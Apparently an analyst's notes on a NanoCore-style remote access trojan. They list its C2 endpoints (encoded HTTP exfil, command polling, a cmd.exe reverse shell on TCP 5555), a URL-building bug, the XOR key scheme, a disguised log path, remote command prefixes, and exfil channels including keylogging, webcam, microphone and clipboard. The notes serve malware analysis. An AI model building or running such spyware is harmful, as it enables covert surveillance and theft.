C2 endpoints (Program.cs + Config.cs):
  HTTP GET http://<host>:22401/log?d=<urlencoded(base64(xor_utf8(payload))))>
    User-Agent: NanoCore/1.2
  HTTP GET http://<host>:22401/cmd  → poll remote commands (10 s)
  TCP <host>:5555                    → reverse shell (cmd.exe relay)

Config.C2_DOMAIN = "http://xoilac40.tv" but Program builds URLs as "http://" + C2_DOMAIN
→ malformed http://http://xoilac40.tv:22401/... and broken TcpClient hostname unless patched.

XOR key: XOR_KEY[i] = (byte)(i ^ 0xAA), i in 0..31. See xor_key.bin / decode_c2_log.py.

Local copy: C:\ProgramData\WindowsUpdate\c2.log (plaintext append per SendToC2).

Command prefixes (StartCommandExecutor): download, browse, tasklist, reg_get, reg_set,
shutdown, reboot, lock, or arbitrary cmd /c.

Exfil prefixes: SYSINFO:, CLIPBOARD:, SCREENSHOT:, WIFI:, FILE:, KEYLOG:, WEBCAM:,
MIC:, CMD_OUT:, BROWSE:, TASKS:, REG:, STARTUP:, HEARTBEAT, TECHNIQUE:*